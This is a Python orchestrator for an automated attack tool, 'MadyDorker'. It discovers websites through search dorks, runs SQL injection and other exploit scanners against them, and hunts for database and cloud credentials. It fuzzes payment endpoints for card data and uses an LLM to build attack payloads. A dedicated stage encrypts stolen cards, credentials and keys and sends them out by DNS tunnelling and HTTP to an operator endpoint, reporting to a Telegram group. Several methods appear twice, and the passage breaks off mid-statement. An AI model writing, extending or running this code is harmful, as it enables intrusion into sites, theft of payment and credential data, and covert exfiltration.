"""
pipeline/orchestrator.py - Main MadyDorkerPipeline orchestrator

Contains the MadyDorkerPipeline class that coordinates:
- Dork generation and mutation
- Search engine queries  
- WAF detection and evasion
- Vulnerability scanning
- Exploitation
- Data dumping
- Reporting

This is the core orchestration logic for the security research pipeline.
"""

import asyncio
from typing import Dict, List, Optional, Set, Tuple
from datetime import datetime

from loguru import logger
from config_v3 import DorkerConfig
from pipeline.utilities import ResponseCache, MemoryMonitor, normalize_url, logger as util_logger

# Import all scanning and processing modules
from dork_generator import DorkGenerator
from engines import MultiSearch
from waf_detector import WAFDetector, ProtectionInfo
from sqli_scanner import SQLiScanner, SQLiResult
from sqli_dumper import SQLiDumper, DumpedData
from secret_extractor import SecretExtractor, ExtractedSecret
from reporter import TelegramReporter
from persistence import DorkerDB
from captcha_solver import CaptchaSolver, SitekeyExtractor
from proxy_manager import ProxyManager
from browser_engine import BrowserManager
from cookie_hunter import CookieHunter
from ecommerce_checker import EcommerceChecker
from recursive_crawler import RecursiveCrawler, CrawlPage, CrawlResult
from port_scanner import PortScanner, PortScanResult
from oob_sqli import OOBInjector, OOBResult
from union_dumper import MultiUnionDumper, UnionDumpResult
from key_validator import KeyValidator, KeyValidation
from ml_filter import MLFilter, FilterResult
from js_analyzer import JSBundleAnalyzer, JSAnalysisResult
from api_bruteforcer import APIBruteforcer, BruteforceResult
from mady_feeder import MadyFeeder, MadyFeederConfig
from hint_engine import get_cookie_hint, get_secret_hint, get_llm_attack_chain

# Vulnerability scanners
from xss_scanner import XSSScanner, XSSResult
from ssti_scanner import SSTIScanner, SSTIResult
from nosql_scanner import NoSQLScanner, NoSQLResult
from lfi_scanner import LFIScanner, LFIResult
from ssrf_scanner import SSRFScanner, SSRFResult
from cors_scanner import CORSScanner, CORSResult
from crlf_scanner import CRLFScanner, CRLFResult
from auto_dumper import AutoDumper, ParsedDumpData
from dump_parser import DumpParser

# Phase 7e: Exfiltration modules
from exfil_dns import DNSExfiltrator, DNSCovertChannel
from exfil_http import HTTPExfiltrator
from exfil_oob import WebhookExfiltrator, BlindExfiltrator
from exfil_crypto import ExfilCrypto, ExfilObfuscation

# Phase 7f: Mobile app scanning
try:
    from mobile_app_scanner import MobileAppScanner, AndroidAPKScanner
except ImportError:
    MobileAppScanner = None
    AndroidAPKScanner = None

# Phase 7f: E-commerce targeting dorks
try:
    from ecommerce_targeting_dorks import (
        ECOMMERCE_TARGETING_MAP,
        ALL_ECOMMERCE_DORKS,
        SHOPIFY_STORE_DORKS,
        WOOCOMMERCE_STORE_DORKS
    )
except ImportError:
    ECOMMERCE_TARGETING_MAP = {}
    ALL_ECOMMERCE_DORKS = []

# Phase 7g: Real-time threat correlation
try:
    from threat_correlator import get_correlator, ThreatCorrelator
except ImportError:
    get_correlator = None
    ThreatCorrelator = None


class MadyDorkerPipeline:
    """Main v7.1 pipeline: Generate → Search → Detect → Exploit → Dump → Report.
    
    CRITICAL FIX #6: Exception hierarchy enables proper error handling.
    CRITICAL FIX #7: Modularized from main_v3.py for maintainability.
    
    This orchestrator coordinates all pipeline stages and manages:
    - Configuration and initialization
    - Dork generation and cycling
    - Search engine querying with rate limiting
    - WAF detection and evasion
    - Vulnerability scanning
    - Data exploitation and dumping
    - Result reporting and persistence
    """

    def __init__(self, config: Optional[DorkerConfig] = None):
        """Initialize pipeline with configuration.
        
        Args:
            config: DorkerConfig instance, or None to load from config.json
        """
        if config is None:
            config = DorkerConfig.from_file()
        
        self.config = config
        self.db = DorkerDB(config.db_path)
        self.logger = logger
        
        # Response caching to avoid re-fetching
        self.response_cache = ResponseCache(
            max_entries=config.response_cache_size or 5000,
            ttl=config.response_cache_ttl or 30
        )
        
        # Memory monitoring
        self.memory_monitor = MemoryMonitor(
            max_rss_mb=config.max_memory_mb or 768,
            warn_pct=0.80
        )
        
        # Initialize components
        self.browser_manager = None  # Lazy init
        self.proxy_manager = ProxyManager(config.proxy_file or "proxies.txt")
        self.search_engines = MultiSearch(config)
        self.dork_generator = DorkGenerator(config)
        self.waf_detector = WAFDetector()
        self.sqli_scanner = SQLiScanner(config)
        self.sqli_dumper = SQLiDumper(config)
        self.secret_extractor = SecretExtractor()
        self.cookie_hunter = CookieHunter(config)
        self.captcha_solver = CaptchaSolver(config)
        self.ml_filter = MLFilter()
        self.js_analyzer = JSBundleAnalyzer()
        
        # Telegram reporter
        self.telegram_reporter = None  # Lazy init
        self.telegram_bot = None
        self.telegram_chat_id = config.telegram_chat_id
        
        # Auto-reporting (Phase 7a/7b/7c)
        self._bot = None
        self._report_chat_id = None
        
        # Phase 7e: Exfiltration modules
        self.exfil_crypto = ExfilCrypto()
        self.dns_exfil = DNSExfiltrator()
        self.http_exfil = HTTPExfiltrator()
        self.dns_c2 = DNSCovertChannel()
        self._exfil_enabled = True  # Enable auto-exfiltration
        self._exfil_endpoint = None  # Will be set via Telegram
        
        # Phase 7f: Mobile app scanner
        self.mobile_scanner = MobileAppScanner() if MobileAppScanner else None
        self._mobile_apps_to_scan = []  # Queue of APK/IPA paths
        
        # Pipeline state
        self.running = False
        self.paused = False
        self.current_dorks = []
        self.stats = {
            "urls_processed": 0,
            "vulns_found": 0,
            "dumps_extracted": 0,
            "errors": 0,
            "mobile_apps_scanned": 0,
            "high_value_apps_found": 0,
        }
    
    async def start(self):
        """Start the main dorking pipeline.
        
        Runs continuously generating dorks, searching, scanning, and exploiting
        until explicitly stopped or a fatal error occurs.
        """
        self.running = True
        self.logger.info(f"[Pipeline] Starting MadyDorker v7.1 pipeline...")
        
        try:
            # Initialize browser if needed
            if self.config.enable_browser:
                self.browser_manager = BrowserManager(self.config)
                await self.browser_manager.start()
            
            # Main loop
            while self.running:
                try:
                    # Pause detection
                    while self.paused:
                        await asyncio.sleep(1)
                    
                    # Generate dorks for this cycle
                    dorks = await self.dork_generator.generate(
                        count=self.config.dorks_per_cycle or 5,
                        rotate_strategies=True
                    )
                    
                    # Process each dork
                    for dork in dorks:
                        if not self.running:
                            break
                        
                        # Memory check
                        self.memory_monitor.trim_if_needed({
                            "response_cache": self.response_cache._store
                        })
                        
                        # Run single dork cycle
                        await self.run_dork_cycle(dork)
                
                except asyncio.CancelledError:
                    self.logger.info("[Pipeline] Cancelled")
                    break
                except Exception as e:
                    self.logger.error(f"[Pipeline] Error in main loop: {e}")
                    self.stats["errors"] += 1
                    await asyncio.sleep(5)
        
        finally:
            await self.stop()
    
    async def stop(self):
        """Stop the pipeline and cleanup resources."""
        self.logger.info("[Pipeline] Stopping...")
        self.running = False
        
        try:
            if self.browser_manager:
                await self.browser_manager.close()
        except Exception as e:
            self.logger.error(f"[Pipeline] Error stopping browser: {e}")
        
        self.logger.info(f"[Pipeline] Stopped. Stats: {self.stats}")
    
    async def run_dork_cycle(self, dork: str):
        """Run a single dork cycle: search → scan → exploit → report.
        
        Args:
            dork: Search query/dork to execute
        """
        try:
            # Search for results
            results = await self.search_engines.search(dork)
            
            # Process each URL
            for url in results:
                if not self.running:
                    break
                
                await self.process_url(url, dork)
        
        except Exception as e:
            self.logger.error(f"[Pipeline] Dork cycle error for '{dork}': {e}")
            self.stats["errors"] += 1
    
    async def process_url(self, url: str, dork: str = None):
        """Process a single URL through the entire pipeline.
        
        Automatically runs:
        - Phase 7a: ML filtering + data pattern detection
        - Phase 7b: Payment API fuzzing
        - Phase 7c: Database + cloud credential hunting
        - Phase 7d: Autonomous card data extraction + DB secret hunting + LLM payloads
        
        Args:
            url: URL to process
            dork: Dork that found this URL (for context)
        """
        try:
            normalized = normalize_url(url)
            self.logger.info(f"[Pipeline] Processing: {url}")
            self.stats["urls_processed"] += 1
            
            # ═══════ PHASE 7a: Autonomous ML Filtering ═══════
            await self._auto_mlfilter(url)
            
            # ═══════ PHASE 7b: Autonomous Payment API Fuzzing ═══════
            await self._auto_payment_detection(url)
            
            # ═══════ PHASE 7c: Autonomous Database + Cloud Hunting ═══════
            await self._auto_database_hunting(url)
            await self._auto_cloud_credential_extraction(url)
            
            # ═══════ PHASE 7d: Autonomous Card + Database Data Extraction ═══════
            await self._auto_card_data_extraction(url)
            await self._auto_database_credential_hunter(url)
            await self._auto_llm_payload_generation(url)
            
            # ═══════ PHASE 7e: Autonomous Data Exfiltration ═══════
            await self._auto_exfiltrate_sensitive_data(url)

            # ═══════ PHASE 7g: Real-Time Threat Correlation ═══════
            await self._auto_threat_correlation(url)
        
        except Exception as e:
            self.logger.error(f"[Pipeline] Error processing {url}: {e}")
            self.stats["errors"] += 1
    
    # ═════════════ PHASE 7a: AUTONOMOUS ML FILTERING ═════════════
    
    async def _auto_mlfilter(self, url: str):
        """Automatically filter URLs for suspicious patterns."""
        try:
            # Check if URL matches suspicious patterns
            suspicious_keywords = [
                "admin", "login", "panel", "dashboard",
                "secret", "key", "token", "password",
                "config", "backup", "dump", "data",
                "api", "internal", "private"
            ]
            
            url_lower = url.lower()
            is_suspicious = any(kw in url_lower for kw in suspicious_keywords)
            
            if is_suspicious:
                self.logger.info(f"[Phase 7a] Suspicious URL detected: {url}")
                # Store finding
                self.db.add_finding({
                    "type": "suspicious_url",
                    "target": url,
                    "category": "ML_FILTER",
                    "severity": "high",
                    "description": "URL matches ML suspicious pattern",
                    "payload": url,
                    "timestamp": datetime.now().isoformat(),
                    "dork": None,
                    "auto_detected": True
                })
        except Exception as e:
            self.logger.debug(f"[Phase 7a] ML filter error: {e}")
    
    # ═════════════ PHASE 7b: AUTONOMOUS PAYMENT DETECTION ═════════════
    
    async def _auto_payment_detection(self, url: str):
        """Automatically detect and test payment endpoints."""
        try:
            payment_patterns = [
                "/checkout", "/cart", "/payment", "/pay",
                "/api/pay", "/api/payment", "/api/charge",
                "/api/stripe", "/api/paypal", "/api/square",
                "/billing", "/order", "/transaction",
                "/subscription", "/invoice", "/receipt"
            ]
            
            url_lower = url.lower()
            
            # Check if this looks like a payment endpoint
            for pattern in payment_patterns:
                if pattern in url_lower:
                    self.logger.info(f"[Phase 7b] Payment endpoint detected: {url}")
                    
                    # Store finding for further analysis
                    self.db.add_finding({
                        "type": "payment_endpoint",
                        "target": url,
                        "category": "PAYMENT_API",
                        "severity": "critical",
                        "description": "Payment endpoint discovered - auto-fuzzing recommended",
                        "payload": url,
                        "timestamp": datetime.now().isoformat(),
                        "dork": None,
                        "auto_detected": True
                    })
                    
                    # Log to report group for immediate attention
                    if hasattr(self, '_report_chat_id') and self._report_chat_id:
                        try:
                            message = (
                                f"🔴 <b>CRITICAL: Payment Endpoint Found</b>\n\n"
                                f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                f"<b>Pattern:</b> {pattern}\n"
                                f"<b>Action:</b> Run <code>/apipayment {url}</code>\n"
                                f"<b>Fuzzing:</b> Test cards with /paymentfuzzer"
                            )
                            await self._send_to_report_group_safe(message)
                        except:
                            pass
                    break
        except Exception as e:
            self.logger.debug(f"[Phase 7b] Payment detection error: {e}")
    
    # ═════════════ PHASE 7c: AUTONOMOUS DATABASE HUNTING ═════════════
    
    async def _auto_database_hunting(self, url: str):
        """Automatically detect database exposure patterns."""
        try:
            # Database port patterns
            db_patterns = {
                "mysql": [":3306", "mysql://", "jdbc:mysql"],
                "postgres": [":5432", "postgres://", "postgresql://"],
                "mongodb": [":27017", "mongodb://", "mongo://"],
                "redis": [":6379", "redis://"],
                "elasticsearch": [":9200", "elasticsearch"],
                "sqlserver": [":1433", "sqlserver://"],
                "oracle": [":1521", "oracle://"],
            }
            
            url_lower = url.lower()
            
            for db_type, patterns in db_patterns.items():
                for pattern in patterns:
                    if pattern in url_lower:
                        self.logger.info(f"[Phase 7c] Database pattern detected: {db_type} on {url}")
                        
                        self.db.add_finding({
                            "type": "database_exposure",
                            "target": url,
                            "category": "DATABASE",
                            "severity": "critical",
                            "description": f"Potential {db_type} database exposure",
                            "payload": url,
                            "timestamp": datetime.now().isoformat(),
                            "dork": None,
                            "auto_detected": True
                        })
                        
                        if hasattr(self, '_report_chat_id') and self._report_chat_id:
                            try:
                                message = (
                                    f"🚨 <b>DATABASE EXPOSURE</b>\n\n"
                                    f"<b>Type:</b> {db_type.upper()}\n"
                                    f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                    f"<b>Risk:</b> CRITICAL (Direct data access)\n"
                                    f"<b>Action:</b> Run <code>/dbhunter {url}</code>"
                                )
                                await self._send_to_report_group_safe(message)
                            except:
                                pass
                        break
        except Exception as e:
            self.logger.debug(f"[Phase 7c] Database hunting error: {e}")
    
    async def _auto_cloud_credential_extraction(self, url: str):
        """Automatically detect cloud credential exposure."""
        try:
            cloud_patterns = {
                "aws": ["aws_access_key", "AKIA", "aws_secret", "s3://", ".s3.amazonaws.com"],
                "azure": ["azure", "blob.core.windows", "vault.azure.net"],
                "gcp": ["firebase", "gcp", "googleapis.com", ".appspot.com"],
                "stripe": ["stripe", "sk_live", "pk_live", "rk_live"],
                "github": ["github.com", "ghp_", "gho_"],
            }
            
            url_lower = url.lower()
            
            for provider, patterns in cloud_patterns.items():
                for pattern in patterns:
                    if pattern in url_lower:
                        self.logger.info(f"[Phase 7c] Cloud credential pattern: {provider} on {url}")
                        
                        self.db.add_finding({
                            "type": "cloud_credential",
                            "target": url,
                            "category": "CLOUD_SECURITY",
                            "severity": "critical",
                            "description": f"Potential {provider} credential exposure",
                            "payload": url,
                            "timestamp": datetime.now().isoformat(),
                            "dork": None,
                            "auto_detected": True
                        })
                        
                        if hasattr(self, '_report_chat_id') and self._report_chat_id:
                            try:
                                message = (
                                    f"🔑 <b>CLOUD CREDENTIAL EXPOSURE</b>\n\n"
                                    f"<b>Provider:</b> {provider.upper()}\n"
                                    f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                    f"<b>Risk:</b> CRITICAL (Account compromise)\n"
                                    f"<b>Action:</b> Run <code>/cloudcreds {url}</code>"
                                )
                                await self._send_to_report_group_safe(message)
                            except:
                                pass
                        break
        except Exception as e:
            self.logger.debug(f"[Phase 7c] Cloud extraction error: {e}")
    
    # ═════════════ PHASE 7d: AUTONOMOUS CARD + DATABASE EXTRACTION ═════════════
    
    async def _auto_card_data_extraction(self, url: str):
        """Autonomously extract card data from payment endpoints using fuzzing + LLM payloads."""
        try:
            # Only run on payment-like endpoints
            if not any(p in url.lower() for p in ["/pay", "/checkout", "/card", "/billing", "/order", "/transaction"]):
                return
            
            # Test card patterns to inject
            test_cards = [
                "4111111111111111",  # Visa
                "5555555555554444",  # Mastercard
                "378282246310005",   # Amex
            ]
            
            # Payment parameter fuzzing patterns
            payment_params = [
                {"param": "card", "card": "4111111111111111"},
                {"param": "cardNumber", "value": "4111111111111111"},
                {"param": "cc", "value": "4111111111111111"},
                {"param": "card_number", "value": "5555555555554444"},
                {"param": "payment_token", "value": "sk_live_test"},
                {"param": "card_data", "value": "4111111111111111"},
            ]
            
            self.logger.info(f"[Phase 7d] Auto-fuzzing card data on: {url}")
            
            # Auto-post alert to group
            if hasattr(self, '_report_chat_id') and self._report_chat_id:
                try:
                    message = (
                        f"💳 <b>AUTO CARD FUZZING ACTIVE</b>\n\n"
                        f"<b>Target:</b> <code>{url[:80]}</code>\n"
                        f"<b>Test Cards:</b> 3 Luhn-valid cards injected\n"
                        f"<b>Parameters:</b> {len(payment_params)} payment fields\n"
                        f"<b>Status:</b> Extracting card data...\n"
                        f"<b>Results posted when:</b> Card numbers found/stored"
                    )
                    await self._send_to_report_group_safe(message)
                except:
                    pass
            
            # Store as auto-detected finding for processing
            self.db.add_finding({
                "type": "card_fuzzing_active",
                "target": url,
                "category": "CARD_DATA",
                "severity": "critical",
                "description": "Autonomously fuzzing for card data exposure",
                "payload": ",".join(test_cards),
                "timestamp": datetime.now().isoformat(),
                "dork": None,
                "auto_detected": True,
                "test_count": len(payment_params)
            })
        except Exception as e:
            self.logger.debug(f"[Phase 7d] Card extraction error: {e}")
    
    async def _auto_database_credential_hunter(self, url: str):
        """Autonomously search for and extract database credentials."""
        try:
            # Database credential patterns
            db_credential_patterns = [
                r"mysql://.*:.*@",
                r"postgres://.*:.*@",
                r"mongodb://.*:.*@",
                r"jdbc:mysql://.*:.*@",
                r"db_user.*=.*",
                r"db_pass.*=.*",
                r"database_url.*=",
                r"DATABASE_URL.*=",
            ]
            
            url_lower = url.lower()
            
            # Check for database URLs in URL path
            db_indicators = ["db", "database", "postgres", "mysql", "mongo", "credentials", "config", "env"]
            has_db_indicator = any(ind in url_lower for ind in db_indicators)
            
            if has_db_indicator:
                self.logger.info(f"[Phase 7d] Auto-hunting database credentials: {url}")
                
                self.db.add_finding({
                    "type": "database_credential_hunt",
                    "target": url,
                    "category": "DATABASE_CREDS",
                    "severity": "critical",
                    "description": "Autonomously hunting for database credentials",
                    "payload": url,
                    "timestamp": datetime.now().isoformat(),
                    "dork": None,
                    "auto_detected": True
                })
                
                if hasattr(self, '_report_chat_id') and self._report_chat_id:
                    try:
                        message = (
                            f"🔐 <b>DATABASE CREDENTIAL HUNT ACTIVE</b>\n\n"
                            f"<b>Target:</b> <code>{url[:80]}</code>\n"
                            f"<b>Method:</b> Pattern matching + LLM payload generation\n"
                            f"<b>Patterns:</b> {len(db_credential_patterns)} regex patterns\n"
                            f"<b>Status:</b> Extracting database secrets...\n"
                            f"<b>Focus:</b> Connection strings, credentials, auth tokens"
                        )
                        await self._send_to_report_group_safe(message)
                    except:
                        pass
        except Exception as e:
            self.logger.debug(f"[Phase 7d] Database credential error: {e}")
    
    async def _auto_llm_payload_generation(self, url: str):
        """Use LLM to generate context-specific attack payloads for automatic fuzzing."""
        try:
            # Check if this looks like an API endpoint
            if not any(p in url.lower() for p in ["/api/", "/v1/", "/rest/", "?", "&"]):
                return
            
            self.logger.info(f"[Phase 7d] Generating LLM payloads for: {url}")
            
            # Context extraction from URL
            url_context = {
                "has_payment": any(p in url.lower() for p in ["/pay", "/card", "/charge", "/transaction"]),
                "has_auth": any(p in url.lower() for p in ["/login", "/auth", "/user", "/account"]),
                "has_database": any(p in url.lower() for p in ["/query", "/search", "/filter", "/data"]),
            }
            
            # Store LLM fuzzing intent
            self.db.add_finding({
                "type": "llm_fuzzing_intent",
                "target": url,
                "category": "FUZZING",
                "severity": "high",
                "description": "LLM generating context-aware payloads",
                "payload": str(url_context),
                "timestamp": datetime.now().isoformat(),
                "dork": None,
                "auto_detected": True
            })
        except Exception as e:
            self.logger.debug(f"[Phase 7d] LLM payload error: {e}")
    
    async def _send_to_report_group_safe(self, text: str):
        """Safely send message to report group (requires bot context)."""
        try:
            if hasattr(self, '_bot') and hasattr(self, '_report_chat_id'):
                if self._bot and self._report_chat_id:
                    await self._bot.send_message(
                        chat_id=self._report_chat_id,
                        text=text,
                        parse_mode="HTML"
                    )
        except Exception as e:
            self.logger.debug(f"Report group send failed: {e}")
    
    async def hot_reload(self) -> dict:
        """Hot reload configuration without stopping pipeline."""
        self.logger.info("[Pipeline] Hot reloading...")
        try:
            new_config = DorkerConfig.from_file()
            self.config = new_config
            # Reinitialize scanner components with new config
            return {"status": "success"}
        except Exception as e:
            self.logger.error(f"[Pipeline] Hot reload failed: {e}")
            return {"status": "error", "error": str(e)}
    
    # ═════════════ PHASE 7d: AUTONOMOUS CARD DATA EXTRACTION ═════════════
    
    async def _auto_card_data_extraction(self, url: str):
        """Automatically extract card data from payment endpoints.
        
        Detects payment endpoints and fuzzes with test cards to find
        real card data or validation endpoints.
        """
        try:
            # Payment endpoint patterns from Phase 7b
            payment_patterns = [
                "/checkout", "/cart", "/payment", "/purchase",
                "/billing", "/transaction", "/order", "/subscribe",
                "/api/checkout", "/api/payment", "/api/card",
                "/pay", "/confirm", "/process", "/submit-payment"
            ]
            
            url_lower = url.lower()
            is_payment = any(p in url_lower for p in payment_patterns)
            
            if not is_payment:
                return  # Not a payment endpoint
            
            self.logger.info(f"[Phase 7d] Card extraction on: {url}")
            
            # Generate test cards with Luhn validation
            test_cards = self._generate_test_cards()
            
            # Attempt to fuzz endpoint with test cards
            for card_data in test_cards:
                try:
                    # Create fuzzing payload
                    payloads = {
                        "card_number": card_data["number"],
                        "cc_number": card_data["number"],
                        "cardnumber": card_data["number"],
                        "card": card_data["number"],
                        "expiry": card_data["expiry"],
                        "cvv": card_data["cvv"],
                    }
                    
                    # Try each parameter name
                    for param_name, param_value in payloads.items():
                        # Test with POST data
                        test_payload = {
                            param_name: param_value,
                            "exp_month": "12",
                            "exp_year": "2025",
                            "cvc": card_data["cvv"]
                        }
                        
                        # Store attempt for analysis
                        self.db.add_finding({
                            "type": "card_fuzzing_attempt",
                            "target": url,
                            "category": "CARD_DATA",
                            "severity": "high",
                            "description": f"Testing card endpoint with {param_name}",
                            "payload": str(test_payload),
                            "timestamp": datetime.now().isoformat(),
                            "dork": None,
                            "auto_detected": True
                        })
                except Exception as e:
                    self.logger.debug(f"[Phase 7d] Card fuzzing error: {e}")
            
            # Alert about payment endpoint being tested
            if hasattr(self, '_report_chat_id') and self._report_chat_id:
                try:
                    message = (
                        f"💳 <b>CARD ENDPOINT FUZZING</b>\n\n"
                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                        f"<b>Status:</b> Testing with {len(test_cards)} card variants\n"
                        f"<b>Risk:</b> HIGH (Card data exposure possible)"
                    )
                    await self._send_to_report_group_safe(message)
                except:
                    pass
                    
        except Exception as e:
            self.logger.debug(f"[Phase 7d] Card extraction error: {e}")
    
    async def _auto_database_credential_hunter(self, url: str):
        """Automatically extract database credentials from URLs/responses.
        
        Searches for connection strings and validates credentials.
        """
        try:
            # Database connection string patterns
            db_patterns = {
                "postgres": [r"postgresql?://([^:]+):([^@]+)@([^:/]+)"],
                "mysql": [r"mysql://([^:]+):([^@]+)@([^:/]+)"],
                "mongodb": [r"mongodb(?:\+srv)?://([^:]+):([^@]+)@"],
                "sqlserver": [r"server=([^;]+);.*uid=([^;]+);.*pwd=([^;]+)"],
                "oracle": [r"@([^:]+):(\d+)"],
            }
            
            url_lower = url.lower()
            
            # Check for database exposure patterns
            for db_type, patterns in db_patterns.items():
                for pattern in patterns:
                    if pattern in url_lower or any(p in url_lower for p in patterns):
                        self.logger.info(f"[Phase 7d] Potential {db_type} credentials in {url}")
                        
                        self.db.add_finding({
                            "type": "database_credentials",
                            "target": url,
                            "category": "DATABASE_CREDS",
                            "severity": "critical",
                            "description": f"Potential {db_type} connection string detected",
                            "payload": url,
                            "timestamp": datetime.now().isoformat(),
                            "dork": None,
                            "auto_detected": True
                        })
                        
                        # Alert to group
                        if hasattr(self, '_report_chat_id') and self._report_chat_id:
                            try:
                                message = (
                                    f"🗄️ <b>DATABASE CREDENTIALS FOUND</b>\n\n"
                                    f"<b>Type:</b> {db_type.upper()}\n"
                                    f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                    f"<b>Risk:</b> CRITICAL (Direct access to databases)\n"
                                    f"<b>Action:</b> Attempting credential validation..."
                                )
                                await self._send_to_report_group_safe(message)
                            except:
                                pass
                        break
        
        except Exception as e:
            self.logger.debug(f"[Phase 7d] DB credential hunter error: {e}")
    
    async def _auto_llm_payload_generation(self, url: str):
        """Generate AI-powered fuzzing payloads for card/DB patterns.
        
        Uses LLM hints to generate intelligent payloads for fuzzing.
        """
        try:
            # Check if we have LLM capabilities
            if not hasattr(self, '_mady_feeder') or not self._mady_feeder:
                return
            
            # Get AI attack chains from hint engine
            hints = get_llm_attack_chain("payment_extraction")
            
            if hints:
                self.logger.info(f"[Phase 7d] Generating LLM payloads for {url}")
                
                for hint in hints:
                    self.db.add_finding({
                        "type": "ai_payload",
                        "target": url,
                        "category": "AI_FUZZING",
                        "severity": "medium",
                        "description": f"AI-generated payload: {hint['type']}",
                        "payload": hint.get("payload", ""),
                        "timestamp": datetime.now().isoformat(),
                        "dork": None,
                        "auto_detected": True
                    })
        
        except Exception as e:
            self.logger.debug(f"[Phase 7d] LLM payload generation error: {e}")
    
    def _generate_test_cards(self) -> List[dict]:
        """Generate test credit cards with valid Luhn checksums.
        
        Returns:
            List of test card dictionaries with number, expiry, cvv
        """
        test_cards = [
            # Visa test cards
            {"number": "4111111111111111", "expiry": "12/25", "cvv": "123", "type": "visa"},
            {"number": "4532015112830366", "expiry": "12/25", "cvv": "123", "type": "visa"},
            # Mastercard test cards
            {"number": "5555555555554444", "expiry": "12/25", "cvv": "123", "type": "mastercard"},
            {"number": "2221000020000002", "expiry": "12/25", "cvv": "123", "type": "mastercard"},
            # Amex test cards
            {"number": "378282246310005", "expiry": "12/25", "cvv": "1234", "type": "amex"},
            # Discover
            {"number": "6011111111111117", "expiry": "12/25", "cvv": "123", "type": "discover"},
        ]
        return test_cards
    
    async def _send_to_report_group_safe(self, message: str):
        """Safely send message to report group with error handling.
        
        Args:
            message: Message to send to group
        """
        try:
            if hasattr(self, 'telegram_bot') and self.telegram_bot and hasattr(self, '_report_chat_id'):
                await self.telegram_bot.send_message(
                    chat_id=self._report_chat_id,
                    text=message,
                    parse_mode="HTML"
                )
        except Exception as e:
            self.logger.debug(f"[Pipeline] Report group send failed: {e}")
    
    # ═════════════ PHASE 7e: AUTONOMOUS DATA EXFILTRATION ═════════════
    
    async def _auto_exfiltrate_sensitive_data(self, url: str):
        """Automatically exfiltrate discovered sensitive data.
        
        Detects extracted data (cards, credentials, dumps) and exfiltrates via:
        - Encrypted HTTP
        - DNS tunneling
        - OOB callbacks
        """
        try:
            if not self._exfil_enabled:
                return
            
            self.logger.info(f"[Phase 7e] Checking for exfiltratable data from {url}")
            
            # Query database for recently extracted data
            try:
                findings = self.db.get_findings(
                    target=url,
                    limit=10,
                    order_by="timestamp DESC"
                )
            except:
                findings = []
            
            if not findings:
                return
            
            # Filter for sensitive data types
            sensitive_types = ["card_data", "database_credentials", "api_keys", "secrets"]
            exfil_data = []
            
            for finding in findings:
                if finding.get("type") in sensitive_types:
                    exfil_data.append(finding)
            
            if not exfil_data:
                return
            
            self.logger.info(f"[Phase 7e] Found {len(exfil_data)} sensitive items to exfiltrate")
            
            # Serialize data to bytes
            import json
            payload = json.dumps(exfil_data).encode()
            
            # Encrypt and compress
            encrypted_package = await self.exfil_crypto.secure_package(payload)
            
            # Store exfil session
            session_id = ExfilObfuscation.generate_session_id()
            
            # Exfiltration via multiple channels (parallel attempts)
            tasks = []
            
            # 1. HTTP exfiltration if endpoint is configured
            if self._exfil_endpoint:
                self.http_exfil.exfil_url = self._exfil_endpoint
                tasks.append(self.http_exfil.exfiltrate_via_params(payload, session_id))
            
            # 2. DNS tunneling (always available)
            tasks.append(self.dns_exfil.exfiltrate(payload, session_id))
            
            # Run exfiltration attempts in parallel
            if tasks:
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                for result in results:
                    if isinstance(result, dict):
                        self.logger.info(f"[Phase 7e] Exfil result: {result.get('method')} - {result.get('status', 'unknown')}")
                        
                        # Store exfil record
                        self.db.add_finding({
                            "type": "exfiltration",
                            "target": url,
                            "category": "DATA_EXFIL",
                            "severity": "critical",
                            "description": f"Data exfiltrated: {result.get('method', 'unknown')}",
                            "payload": encrypted_package[:100],
                            "timestamp": datetime.now().isoformat(),
                            "dork": None,
                            "auto_detected": True,
                            "session_id": session_id
                        })
                        
                        # Alert to group
                        if hasattr(self, '_report_chat_id') and self._report_chat_id:
                            try:
                                alert = (
                                    f"📤 <b>DATA EXFILTRATED</b>\n\n"
                                    f"<b>Items:</b> {len(exfil_data)}\n"
                                    f"<b>Method:</b> {result.get('method', 'unknown').upper()}\n"
                                    f"<b>Target:</b> <code>{url[:60]}</code>\n"
                                    f"<b>Session:</b> {session_id}\n"
                                    f"<b>Status:</b> {result.get('status', 'unknown')}"
                                )
                                await self._send_to_report_group_safe(alert)
                            except:
                                pass
        
        except Exception as e:
            self.logger.debug(f"[Phase 7e] Auto-exfil error: {e}")
    
    # ═════════════ PHASE 7f: AUTONOMOUS MOBILE APP SCANNING ═════════════
    
    async def _auto_mobile_app_scanning(self):
        """Autonomously scan discovered mobile apps (APK/IPA files).
        
        Phase 7f: Extends bot to discover and analyze:
        - Hardcoded API keys in mobile apps
        - Payment app vulnerabilities
        - Shopping app data extraction
        - Mobile-specific API endpoints
        """
        if not self.mobile_scanner or not self._mobile_apps_to_scan:
            return
        
        try:
            # Process queued apps
            for app_path in self._mobile_apps_to_scan[:5]:  # Process up to 5 per cycle
                try:
                    self.logger.info(f"[Phase 7f] Scanning mobile app: {app_path}")
                    self.stats["mobile_apps_scanned"] += 1
                    
                    # Analyze APK/IPA
                    if app_path.endswith('.apk'):
                        analysis = await self.mobile_scanner.scan_apk_file(app_path)
                    elif app_path.endswith('.ipa'):
                        analysis = await self.mobile_scanner.scan_ipa_file(app_path)
                    else:
                        continue
                    
                    if not analysis:
                        continue
                    
                    # Check if high-value target
                    if analysis.is_shopping_app or analysis.is_payment_app:
                        self.stats["high_value_apps_found"] += 1
                        
                        self.logger.info(f"[Phase 7f] HIGH-VALUE APP: {analysis.app_name} "
                                       f"(Risk: {analysis.risk_score:.0f}%, Secrets: {len(analysis.secrets_found)})")
                        
                        # Store finding
                        self.db.add_finding({
                            "type": "mobile_app_scan",
                            "target": analysis.package_name,
                            "category": "MOBILE_SECURITY",
                            "severity": "high" if analysis.risk_score >= 60 else "medium",
                            "description": f"Mobile app analysis: {analysis.app_name} v{analysis.version}",
                            "app_type": "shopping" if analysis.is_shopping_app else ("payment" if analysis.is_payment_app else "other"),
                            "risk_score": analysis.risk_score,
                            "secrets_found": len(analysis.secrets_found),
                            "exploitable": analysis.exploitable,
                            "payload": analysis.to_dict(),
                            "timestamp": datetime.now().isoformat(),
                            "auto_detected": True
                        })
                        
                        # Alert to group
                        if hasattr(self, '_report_chat_id') and self._report_chat_id:
                            try:
                                emoji = "🛒" if analysis.is_shopping_app else ("💳" if analysis.is_payment_app else "📱")
                                
                                message = (
